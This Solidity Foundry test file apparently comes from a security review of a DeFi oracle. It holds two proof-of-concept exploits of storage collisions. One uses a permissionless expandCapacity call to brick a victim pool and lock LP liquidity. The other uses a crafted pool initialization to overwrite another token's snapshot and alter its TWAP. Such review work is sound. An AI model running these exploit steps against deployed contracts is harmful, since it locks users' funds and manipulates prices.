// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {Test, console} from "forge-std/Test.sol";
import {Core} from "../../../src/Core.sol";
import {Oracle} from "../../../src/extensions/Oracle.sol";
import {Positions} from "../../../src/Positions.sol";
import {Router} from "../../../src/Router.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {PoolConfig} from "../../../src/types/poolConfig.sol";
import {Observation} from "../../../src/types/observation.sol";
import {Snapshot} from "../../../src/types/snapshot.sol";
import {Counts} from "../../../src/types/counts.sol";
import {SqrtRatio} from "../../../src/types/sqrtRatio.sol";
import {MIN_TICK, MAX_TICK} from "../../../src/math/constants.sol";
import {tickToSqrtRatio} from "../../../src/math/ticks.sol";
import {BMockToken} from "../B/BMockToken.sol";

/// P4 oracle storage-collision items (B-D01, F-S10). Real Core / Oracle / Positions / Router.
contract P4Oracle is Test {
    Core core;
    Oracle oracle;
    Positions positions;
    Router router;
    address lp = address(0xA11CE);
    address trader = address(0x7EAD);
    address attacker = address(0xBAD);
    uint256 T0 = 1_000_000;

    function setUp() public {
        vm.warp(T0);
        core = new Core();
        address oracleAddr = address(uint160(0x51) << 152);
        deployCodeTo("src/extensions/Oracle.sol:Oracle", abi.encode(ICore(payable(address(core)))), oracleAddr);
        oracle = Oracle(oracleAddr);
        positions = new Positions(ICore(payable(address(core))), address(this), 0, 0);
        router = new Router(ICore(payable(address(core))));
    }

    function _victimPool(address V) internal returns (PoolKey memory key, uint256 id) {
        deployCodeTo("test/review/B/BMockToken.sol:BMockToken", abi.encode("V", "V", uint8(18)), V);
        key = oracle.getPoolKey(V);
        core.initializePool(key, 1000);
        oracle.expandCapacity(V, 4);
        BMockToken(V).mint(lp, 1e30);
        BMockToken(V).mint(trader, 1e30);
        vm.deal(lp, 100 ether);
        vm.deal(trader, 100 ether);
        vm.prank(lp);
        BMockToken(V).approve(address(positions), type(uint256).max);
        vm.prank(trader);
        BMockToken(V).approve(address(router), type(uint256).max);
        vm.prank(lp);
        (id,,,) = positions.mintAndDeposit{value: 10 ether}(key, MIN_TICK, MAX_TICK, 10 ether, 1e26, 0);
        vm.warp(T0 + 100);
        vm.prank(trader);
        router.swap{value: 0.1 ether}(key, false, int128(0.1 ether), SqrtRatio.wrap(0), 0); // snapshot 1
        vm.warp(T0 + 200);
    }

    // ---------------------------------------------------------------- B-D01
    // Victim token V whose low 32 address bits are small (here 5). Attacker T = V >> 32. Oracle.expandCapacity(T, 6) is
    // permissionless and writes 1 into slots (T<<32)|0..5, one of which is V itself = V's Counts word.
    function test_BD01_expandCapacityOverwritesVictimCounts() public {
        address V = address(uint160(0xC0FFEE) << 136 | uint160(5));
        (PoolKey memory key, uint256 id) = _victimPool(V);

        Counts before = Counts.wrap(vm.load(address(oracle), bytes32(uint256(uint160(V)))));
        assertGt(before.count(), 0);
        (uint128 liq,,,,) = positions.getPositionFeesAndLiquidity(id, key, MIN_TICK, MAX_TICK);
        assertGt(liq, 0);

        address T = address(uint160(uint256(uint160(V)) >> 32));
        uint256 g = gasleft();
        vm.prank(attacker);
        oracle.expandCapacity(T, 6);
        console.log("attacker gas for expandCapacity(T, 6)", g - gasleft());

        Counts after_ = Counts.wrap(vm.load(address(oracle), bytes32(uint256(uint160(V)))));
        emit log_named_bytes32("V counts before", Counts.unwrap(before));
        emit log_named_bytes32("V counts after ", Counts.unwrap(after_));
        assertEq(uint256(Counts.unwrap(after_)), 1, "victim Counts overwritten with 1 (count 0, capacity 0)");
        assertEq(after_.count(), 0);

        // victim pool is now bricked: LP cannot withdraw, swaps revert, oracle reads revert
        vm.warp(T0 + 300);
        vm.prank(lp);
        vm.expectRevert(); // Panic 0x12 (mod by zero) in maybeInsertSnapshot
        positions.withdraw(id, key, MIN_TICK, MAX_TICK, liq);

        vm.prank(trader);
        vm.expectRevert();
        router.swap{value: 0.1 ether}(key, false, int128(0.1 ether), SqrtRatio.wrap(0), 0);

        vm.expectRevert();
        oracle.extrapolateSnapshot(V, block.timestamp);

        // nobody can repair it: expandCapacity(V, n) keeps count = 0
        oracle.expandCapacity(V, 10);
        vm.prank(lp);
        vm.expectRevert();
        positions.withdraw(id, key, MIN_TICK, MAX_TICK, liq);
        console.log("LP liquidity locked", liq);
        console.log("ETH held by Core for the pool (wei)", address(core).balance);
    }

    // ---------------------------------------------------------------- F-S10
    // Token X with 32 leading zero bits (TUSD-like). Its snapshot slot (X<<32)|1 is the Counts slot of address
    // B = (X<<32)|1. Anyone creating an oracle pool for B overwrites X's snapshot #1.
    function test_FS10_snapshotSlotEqualsAnotherAddressCountsSlot() public {
        address X = 0x0000000000085d4780B73119b644AE5ecd22b376;
        _victimPool(X);
        uint256[] memory ts = new uint256[](2);
        ts[0] = T0 + 50;
        ts[1] = T0 + 200;
        Observation[] memory o = oracle.getExtrapolatedSnapshotsForSortedTimestamps(X, ts);
        int256 honest = (int256(o[1].tickCumulative()) - int256(o[0].tickCumulative())) / 150;
        bytes32 s1 = vm.load(address(oracle), bytes32((uint256(uint160(X)) << 32) | 1));
        assertEq(Snapshot.wrap(s1).timestamp(), uint32(T0 + 100));

        address B = address(uint160((uint256(uint160(X)) << 32) | 1));
        PoolKey memory evil =
            PoolKey({token0: address(0), token1: B, config: PoolConfig.wrap(bytes32(uint256(uint160(address(oracle))) << 96))});
        vm.prank(attacker);
        core.initializePool(evil, -500000);

        bytes32 s1After = vm.load(address(oracle), bytes32((uint256(uint160(X)) << 32) | 1));
        assertTrue(s1After != s1, "X snapshot #1 overwritten by B's Counts");
        emit log_named_int("honest avg tick", honest);
        try oracle.getExtrapolatedSnapshotsForSortedTimestamps(X, ts) returns (Observation[] memory o2) {
            int256 bad = (int256(o2[1].tickCumulative()) - int256(o2[0].tickCumulative())) / 150;
            emit log_named_int("avg tick after attack", bad);
            assertTrue(bad != honest, "TWAP changed");
        } catch {
            emit log("oracle read for X reverts after attack");
        }
    }
}
